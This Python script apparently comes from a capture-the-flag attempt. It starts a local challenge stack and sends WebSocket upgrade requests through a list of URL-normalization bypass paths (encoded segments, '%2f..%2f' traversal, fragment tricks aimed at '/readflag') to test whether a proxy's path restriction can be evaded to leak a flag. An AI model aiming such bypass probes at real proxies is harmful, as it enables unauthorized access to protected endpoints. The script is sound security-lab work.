#!/usr/bin/env python3
from __future__ import annotations

import base64
import importlib.util
import json
import os
import socket
import time
from pathlib import Path


CHAL = Path(__file__).resolve().parents[2]
ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "upgrade_url_normalization_probe"
BASE_PATH = ATTEMPT / "raw_upgrade_proxy_probe.py"
LOCAL_FLAG = "NHNC{UPGRADE_URL_NORM_LOCAL_FLAG}"


def load_base():
    spec = importlib.util.spec_from_file_location("raw_upgrade_proxy_probe_base_urlnorm", BASE_PATH)
    if spec is None or spec.loader is None:
        raise RuntimeError("cannot load base harness")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    mod.OUT = OUT
    mod.RUNTIME = OUT / "runtime"
    mod.SOCK = OUT / "sock" / "whws.sock"
    mod.NAME = "whcms-codex09-urlnorm"
    return mod


def ws_frame(payload: bytes) -> bytes:
    mask = b"URL!"
    first = b"\x81"
    n = len(payload)
    if n < 126:
        hdr = first + bytes([0x80 | n])
    else:
        hdr = first + bytes([0x80 | 126]) + n.to_bytes(2, "big")
    return hdr + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(payload))


def read_available(sock: socket.socket, seconds: float = 0.75) -> bytes:
    sock.setblocking(False)
    deadline = time.time() + seconds
    chunks = []
    while time.time() < deadline:
        try:
            b = sock.recv(8192)
            if not b:
                break
            chunks.append(b)
        except BlockingIOError:
            time.sleep(0.03)
        except OSError:
            break
    sock.setblocking(True)
    return b"".join(chunks)


def do_case(port: int, target: str, nonce: str) -> dict:
    key = base64.b64encode(os.urandom(16)).decode()
    req = (
        f"GET {target} HTTP/1.1\r\n"
        "Host: 127.0.0.1\r\n"
        "Connection: keep-alive, Upgrade\r\n"
        "Upgrade: websocket\r\n"
        f"Sec-WebSocket-Key: {key}\r\n"
        "Sec-WebSocket-Version: 13\r\n"
        "\r\n"
    ).encode("utf-8", "replace")
    payload = ws_frame(json.dumps({"type": "process", "name": nonce, "folder": nonce}, separators=(",", ":")).encode())
    raw = b""
    error = ""
    try:
        with socket.create_connection(("127.0.0.1", port), timeout=4.0) as sock:
            sock.sendall(req)
            raw = read_available(sock, 0.4)
            if b"101 Switching" in raw:
                sock.sendall(payload)
                raw += read_available(sock, 0.8)
    except OSError as exc:
        error = repr(exc)
    headers, _, body = raw.partition(b"\r\n\r\n")
    return {
        "target": target,
        "error": error,
        "raw_len": len(raw),
        "status_line": headers.splitlines()[0].decode("utf-8", "replace") if headers else "",
        "response_headers": headers[:800].decode("utf-8", "replace"),
        "body_prefix": body[:600].decode("utf-8", "replace"),
        "has_101": b"101 Switching" in raw,
        "has_ready": b'"type":"ready"' in raw,
        "has_not_allowed": b"not allowed" in raw,
        "has_flag": b"NHNC{" in raw or LOCAL_FLAG.encode() in raw,
    }


def main() -> int:
    base = load_base()
    base.prepare()
    port = base.free_port()
    proc = base.start_stack(port)
    nonce = f"codex09urlnorm{int(time.time())}"
    targets = [
        "/ws",
        "/ws?",
        "/ws?x=1",
        "/ws#frag",
        "/ws#frag?x=1",
        "/ws;param",
        "/ws;param?x=1",
        "/ws%3bparam",
        "/%77s",
        "/%77%73",
        "/w%73",
        "/WS",
        "/ws/",
        "/ws/.",
        "/ws/..",
        "/ws%2f",
        "/ws%2f..%2fdebug",
        "/%2fws",
        "//ws",
        "///ws",
        "http://127.0.0.1/ws",
        "http://127.0.0.1/ws?x=1",
        "http://evil.invalid/ws?x=1",
        "ws://127.0.0.1/ws",
        "file:///ws",
        "http://127.0.0.1/%77s?x=1",
        "http://127.0.0.1/ws#frag",
        "http://127.0.0.1/readflag#%2fws",
        "/readflag#%2fws",
    ]
    rows = []
    try:
        base.wait_ready(proc, port)
        rows = [do_case(port, target, nonce) for target in targets]
    finally:
        base.run(["docker", "rm", "-f", base.NAME], timeout=20)
        try:
            proc.wait(timeout=10)
        except Exception:
            proc.kill()
    summary = {
        "nonce": nonce,
        "case_count": len(rows),
        "proxied_targets": [r["target"] for r in rows if r["has_101"] or r["has_ready"]],
        "not_allowed_targets": [r["target"] for r in rows if r["has_not_allowed"]],
        "flag_targets": [r["target"] for r in rows if r["has_flag"]],
        "status_by_target": {r["target"]: r["status_line"] for r in rows},
        "interesting": [
            r for r in rows
            if r["has_101"] or r["has_flag"] or r["status_line"] not in ("HTTP/1.1 404 Not Found", "HTTP/1.1 400 Bad Request")
        ],
    }
    OUT.mkdir(parents=True, exist_ok=True)
    (OUT / "report.json").write_text(json.dumps({"summary": summary, "rows": rows}, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
